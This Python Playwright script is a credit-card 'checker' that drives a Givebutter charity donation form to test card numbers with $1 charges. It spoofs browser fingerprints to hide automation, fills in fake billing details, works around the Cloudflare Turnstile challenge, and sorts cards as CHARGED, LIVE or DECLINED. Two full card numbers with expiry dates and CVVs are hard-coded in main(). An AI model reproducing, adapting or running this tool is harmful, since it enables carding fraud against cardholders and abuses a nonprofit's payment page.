import asyncio
import json
import random
import sys
import time
from playwright.async_api import async_playwright

sys.stdout.reconfigure(line_buffering=True)


async def check_givebutter(card_input):
    parts = card_input.replace("/", "|").split("|")
    if len(parts) < 4:
        return {"status": "ERROR", "message": "Invalid Format"}

    cc, mm, yy, cvv = parts[0].strip(), parts[1].strip(), parts[2].strip(), parts[3].strip()
    if len(yy) == 2:
        yy = "20" + yy

    async with async_playwright() as pw:
        # headless=False عشان xvfb يشغل المتصفح في وضع مرئي
        browser = await pw.chromium.launch(headless=False, args=[
            "--no-sandbox", "--disable-setuid-sandbox", "--disable-dev-shm-usage",
            "--disable-blink-features=AutomationControlled",
            "--window-size=1920,1080",
            "--start-maximized",
        ])
        ctx = await browser.new_context(
            user_agent="Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36",
            viewport={"width": 412, "height": 915},
            locale="en-US",
            is_mobile=True,
            has_touch=True
        )
        await ctx.add_init_script("""
            Object.defineProperty(navigator, 'webdriver', {get: () => undefined});
            Object.defineProperty(navigator, 'plugins', {get: () => [1,2,3,4,5]});
            Object.defineProperty(navigator, 'languages', {get: () => ['en-US','en']});
            Object.defineProperty(navigator, 'hardwareConcurrency', {get: () => 8});
            Object.defineProperty(navigator, 'deviceMemory', {get: () => 8});
        """)
        page = await ctx.new_page()

        all_responses = []
        final_state = {"status": None, "success": False, "insufficient": False}

        async def on_response(response):
            url = response.url or ""
            if "campaign-api" in url or "stripe.com/v1/confirmation" in url:
                try:
                    body = await response.text()
                except:
                    body = ""
                all_responses.append({"status": response.status, "url": url[:200], "body": body[:500]})

        page.on("response", on_response)

        start_time = time.time()

        try:
            print("[*] Opening Givebutter...", flush=True)
            await page.goto("https://givebutter.com/embed/c/mfspdx", wait_until="networkidle", timeout=60000)

            target_frame = None
            for _ in range(40):
                for f in page.frames:
                    if "givebutter.com" in (f.url or "") and "embed" in (f.url or ""):
                        target_frame = f
                        break
                if target_frame:
                    break
                await page.wait_for_timeout(500)

            if not target_frame:
                return {"status": "ERROR", "message": "iframe not found"}

            print("[+] iframe loaded. Waiting 15s for Turnstile...", flush=True)
            await page.wait_for_timeout(15000)

            # ============================================================
            # STEP 1
            # ============================================================
            print("\n[*] STEP 1: amount + email...", flush=True)
            try:
                amt = target_frame.locator('input#amountOtherInput').first
                if await amt.count() > 0:
                    await amt.click()
                    await amt.fill("")
                    await amt.type("1", delay=80)
                    print("[+] Amount = 1", flush=True)
            except Exception as e:
                print(f"[!] Amount: {e}", flush=True)

            try:
                email = target_frame.locator('input[name="email"]').first
                if await email.count() > 0:
                    await email.click()
                    await email.fill(f"wafa{random.randint(1000, 9999)}@gmail.com")
                    print("[+] Email filled", flush=True)
            except:
                pass

            await page.wait_for_timeout(2000)

            print("[*] Step 1 Continue...", flush=True)
            try:
                btn = target_frame.locator('button[type="submit"]:has-text("Continue")').first
                if await btn.count() > 0 and await btn.is_visible():
                    await btn.click(timeout=5000)
                    print("[+] Step 1 Continue clicked", flush=True)
                    await page.wait_for_timeout(3000)
            except Exception as e:
                print(f"[!] Step 1 Continue: {e}", flush=True)

            # ============================================================
            # STEP 2
            # ============================================================
            print("\n[*] STEP 2: comment...", flush=True)
            await page.wait_for_timeout(3000)

            try:
                comment = target_frame.locator('textarea').first
                if await comment.count() > 0:
                    await comment.click()
                    await comment.fill("Gfg")
                    print("[+] Comment filled", flush=True)
            except:
                pass

            try:
                btn = target_frame.locator('button[type="submit"]:has-text("Continue")').last
                if await btn.count() > 0 and await btn.is_visible():
                    await btn.click(timeout=5000)
                    print("[+] Step 2 Continue clicked", flush=True)
                    await page.wait_for_timeout(4000)
            except Exception as e:
                print(f"[!] Step 2 Continue: {e}", flush=True)

            # ============================================================
            # STEP 3
            # ============================================================
            print("\n[*] STEP 3: payment page...", flush=True)
            await page.wait_for_timeout(4000)

            try:
                card = target_frame.locator('input#card').first
                if await card.count() > 0:
                    await card.click(force=True)
                    print("[+] Credit Card selected", flush=True)
                    await page.wait_for_timeout(3000)
            except Exception as e:
                print(f"[!] #card: {e}", flush=True)

            await page.wait_for_timeout(2000)

            print("[*] Filling billing...", flush=True)
            for field, value in [
                ('input[name="first_name"]', "Wafa"),
                ('input[name="last_name"]', "Bro"),
                ('input[name="email"]', f"wafa{random.randint(1000, 9999)}@gmail.com"),
                ('input[name="phone_raw"]', "2017756865"),
                ('input[name="address_1"]', "W232N2950 Roundy Cir E"),
                ('input[name="city"]', "Pewaukee"),
                ('input[name="zipcode"]', "53072"),
            ]:
                try:
                    el = target_frame.locator(field).first
                    if await el.count() > 0 and await el.is_visible():
                        await el.click(force=True)
                        await el.fill("")
                        await el.type(value, delay=30)
                except:
                    pass

            try:
                state = target_frame.locator('select[name="state"]').first
                if await state.count() > 0:
                    await state.select_option("WI")
            except:
                pass

            await page.wait_for_timeout(2000)

            # Stripe iframe
            print("[*] Stripe iframe...", flush=True)
            card_frame = None
            for _ in range(30):
                for f in page.frames:
                    if "js.stripe.com" in (f.url or "") and "elements-inner-payment" in (f.url or ""):
                        card_frame = f
                        break
                if card_frame:
                    break
                await page.wait_for_timeout(1000)

            if not card_frame:
                return {"status": "ERROR", "message": "Stripe iframe not found"}

            await page.wait_for_timeout(2000)

            async def type_card(sel_list, value):
                for sel in sel_list:
                    try:
                        loc = card_frame.locator(sel).first
                        if await loc.count() > 0:
                            await loc.click()
                            await page.keyboard.type(value, delay=100)
                            await page.keyboard.press("Tab")
                            await page.wait_for_timeout(500)
                            return True
                    except:
                        continue
                return False

            print("[*] Typing card...", flush=True)
            await type_card(['input[name="cardnumber"]', 'input[name="number"]'], cc)
            await type_card(['input[name="exp-date"]', 'input[name="expiry"]'], f"{mm}/{yy[-2:]}")
            await type_card(['input[name="cvc"]'], cvv)
            print("[+] Card typed", flush=True)

            await page.wait_for_timeout(3000)

            # ============================================================
            # انتظار Turnstile
            # ============================================================
            print("[*] Checking Turnstile token (max 30s)...", flush=True)
            turnstile_token = None
            for i in range(30):
                try:
                    turnstile_token = await target_frame.evaluate("""() => {
                        const el = document.querySelector('input[name="cf-turnstile-response"]');
                        return el ? el.value : null;
                    }""")
                    if turnstile_token and len(turnstile_token) > 50:
                        print(f"[+] Turnstile OK ({len(turnstile_token)} chars)", flush=True)
                        break
                except:
                    pass
                await page.wait_for_timeout(1000)

            if not turnstile_token or len(turnstile_token) < 50:
                print(f"[!] Turnstile token missing. Trying to click widget...", flush=True)
                try:
                    for f in page.frames:
                        if "challenges.cloudflare.com" in (f.url or ""):
                            checkbox = f.locator('input[type="checkbox"]').first
                            if await checkbox.count() > 0:
                                await checkbox.click(force=True)
                                print("[+] Turnstile widget clicked", flush=True)
                                await page.wait_for_timeout(8000)
                                break
                except:
                    pass

                # إعادة المحاولة
                try:
                    turnstile_token = await target_frame.evaluate("""() => {
                        const el = document.querySelector('input[name="cf-turnstile-response"]');
                        return el ? el.value : null;
                    }""")
                    if turnstile_token and len(turnstile_token) > 50:
                        print(f"[+] Turnstile OK after click", flush=True)
                except:
                    pass

            # ============================================================
            # دوس Pay
            # ============================================================
            print("[*] Clicking Pay...", flush=True)
            pay_clicked = False
            for txt in ["Pay $1.00", "Pay", "Donate", "Give"]:
                try:
                    btn = target_frame.locator(f'button:has-text("{txt}")').last
                    if await btn.count() > 0 and await btn.is_visible():
                        await btn.click(timeout=8000)
                        print(f"[+] '{txt}' clicked", flush=True)
                        pay_clicked = True
                        break
                except:
                    continue

            if not pay_clicked:
                return {"status": "ERROR", "message": "Pay button not found"}

            print("[*] Waiting for result (max 80s)...", flush=True)
            end_time = time.time() + 80
            while time.time() < end_time:
                try:
                    page_text = await target_frame.evaluate("() => document.body ? document.body.innerText : ''")
                    if "Thank you for supporting" in page_text:
                        final_state["success"] = True
                        final_state["status"] = "CHARGED"
                        print("[+] SUCCESS in page!", flush=True)
                        break
                except:
                    pass

                for r in all_responses:
                    if "insufficient" in r["body"].lower() and "funds" in r["body"].lower():
                        final_state["insufficient"] = True
                        final_state["status"] = "LIVE"
                        print("[!] INSUFFICIENT FUNDS!", flush=True)
                        break

                if final_state["status"] in ("LIVE", "CHARGED"):
                    break

                await page.wait_for_timeout(1000)

            elapsed = round(time.time() - start_time, 2)
            print(f"\n[*] Done in {elapsed}s", flush=True)

            print("\n========== KEY RESPONSES ==========", flush=True)
            for r in all_responses[-5:]:
                if "campaign-api" in r["url"]:
                    print(f"[RES] {r['status']} {r['url']}", flush=True)
                    print(f"  {r['body'][:400]}", flush=True)

            if final_state["success"]:
                return {"status": "CHARGED", "message": "Thank you for supporting!", "time": elapsed}
            elif final_state["insufficient"]:
                return {"status": "LIVE", "message": "INSUFFICIENT_FUNDS", "time": elapsed}
            else:
                for r in reversed(all_responses):
                    if "campaign-api" in r["url"]:
                        try:
                            j = json.loads(r["body"])
                            if "errors" in j and j["errors"]:
                                err = j["errors"]
                                if isinstance(err, dict):
                                    msg = list(err.values())[0]
                                    if isinstance(msg, list):
                                        msg = msg[0]
                                else:
                                    msg = str(err[0])
                                return {"status": "DECLINED", "message": str(msg), "time": elapsed}
                        except:
                            pass
                return {"status": "DECLINED", "message": "No charge", "time": elapsed}

        except Exception as e:
            return {"status": "ERROR", "message": f"Exception: {str(e)[:150]}"}
        finally:
            await browser.close()


async def main():
    cards = [
        "4194997006354661|12|26|176",
        "4141700004947146|03|2027|689"
    ]

    for card in cards:
        print(f"\n{'=' * 60}", flush=True)
        print(f"[*] Checking: {card}", flush=True)
        print(f"{'=' * 60}", flush=True)
        result = await check_givebutter(card)
        print(f"\n[+] FINAL: {result}", flush=True)


if __name__ == "__main__":
    asyncio.run(main())
